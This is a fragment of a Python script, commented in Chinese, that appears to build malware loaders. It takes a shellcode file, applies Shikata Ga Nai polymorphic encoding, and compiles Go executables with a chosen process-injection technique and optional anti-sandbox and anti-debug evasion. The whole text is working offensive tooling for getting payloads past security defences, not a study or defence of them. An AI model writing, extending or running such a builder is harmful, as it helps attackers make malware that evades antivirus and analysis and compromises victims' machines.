    elif sys.argv[i] == '--technique' and i + 1 < len(sys.argv):
        technique_arg = sys.argv[i + 1]
        i += 2
    elif sys.argv[i] == '-n' and i + 1 < len(sys.argv):
        n_count = int(sys.argv[i + 1])
        i += 2
    elif sys.argv[i] == '--antisanbox':
        antisanbox = True
        i += 1
    elif sys.argv[i] == '--antidebug':
        antidebug = True
        i += 1
    else:
        i += 1

# 确定要生成的技术列表
if technique_arg == 'all':
    techniques = list(VALID_TECHNIQUES)
elif technique_arg:
    if technique_arg not in VALID_TECHNIQUES:
        print(f'[!] 未知注入技术: {technique_arg}')
        print(f'可用: {", ".join(VALID_TECHNIQUES)} / all')
        sys.exit(1)
    techniques = [technique_arg]
elif n_count:
    n = min(n_count, len(VALID_TECHNIQUES))
    techniques = random.sample(VALID_TECHNIQUES, n)
else:
    techniques = [random.choice(VALID_TECHNIQUES)]

TOTAL_STEPS = 3

# ══════════════════════════════════════════
# Step 1: 环境检查 + 清理
# ══════════════════════════════════════════
step(1, TOTAL_STEPS, '环境检查 & 清理残留文件')

os.makedirs(output_dir, exist_ok=True)

cleaned = 0
skipped = 0
for pattern in [f'{output_dir}/*.go', f'{output_dir}/*.exe', f'{output_dir}/.eout*', f'{output_dir}/*_sgn.bin']:
    for f in globmod.glob(pattern):
        try:
            os.remove(f)
            cleaned += 1
        except PermissionError:
            skipped += 1
if cleaned:
    print(f'  已清理 {cleaned} 个残留文件')
if skipped:
    print(f'  [!] {skipped} 个文件被占用，跳过（可能正在运行）')

if not os.path.exists(shellcode_path):
    print(f'  [!] 错误: 找不到 {shellcode_path}')
    sys.exit(1)

sc_size = os.path.getsize(shellcode_path)
print(f'  输入: {shellcode_path} ({sc_size} bytes)')
print(f'  输出目录: {output_dir}/')
print(f'  计划生成: {len(techniques)} 个 ({", ".join(techniques)})')

if not os.path.exists(SGN_PATH):
    print(f'  [!] 错误: 找不到 {SGN_PATH}')
    sys.exit(1)
print(f'  SGN: {SGN_PATH}')

base_name = os.path.splitext(os.path.basename(shellcode_path))[0]

# ══════════════════════════════════════════
# Step 2: SGN 多态编码（只做一次）
# ══════════════════════════════════════════
step(2, TOTAL_STEPS, 'SGN 多态编码 (Shikata Ga Nai)')

sgn_output = os.path.join(output_dir, base_name + '_sgn.bin')
cmd = [SGN_PATH, '-i', shellcode_path, '-o', sgn_output, '-a', '64', '-c', '3']
r = subprocess.run(cmd, capture_output=True)
if r.returncode != 0 or not os.path.exists(sgn_output):
    print(f'  [!] SGN 编码失败!')
    print(r.stderr.decode('utf-8', errors='replace'))
    sys.exit(1)

sgn_size = os.path.getsize(sgn_output)
print(f'  编码前: {sc_size} bytes')
print(f'  编码后: {sgn_size} bytes (+{sgn_size - sc_size} bytes 解码 stub)')

with open(sgn_output, 'rb') as f:
    shellcode = f.read()

sc_bytes = ','.join(f'0x{b:02X}' for b in shellcode)

# ══════════════════════════════════════════
# Step 3: 逐技术生成 + 编译 + 验证
# ══════════════════════════════════════════
step(3, TOTAL_STEPS, f'生成 & 编译 & 验证 ({len(techniques)} 个技术)')

results = []
for i, tech in enumerate(techniques, 1):
    ret = build_one(tech, shellcode, sc_bytes, output_dir, base_name, i, len(techniques), antisanbox, antidebug)
    if ret:
        results.append((tech, *ret))

# ══════════════════════════════════════════
# 完成
# ══════════════════════════════════════════
print(f'\n{"="*50}')
if not results:
    print(f'  [!] 全部编译失败!')
    print(f'{"="*50}')
    sys.exit(1)

print(f'  [OK] 打包完成! ({len(results)}/{len(techniques)} 成功)')
print(f'{"="*50}')
print(f'  SGN 编码: {sc_size} → {sgn_size} bytes')
print()

for tech, exe_path, exe_size, tech_desc in results:
    print(f'  [{tech}] {os.path.basename(exe_path)}')
    print(f'    大小: {exe_size:,} bytes ({exe_size/1024:.1f} KB)')
    print(f'    技术: {tech_desc}')
    print(f'    路径: {os.path.abspath(exe_path)}')
    print()

print(f'{"="*50}')
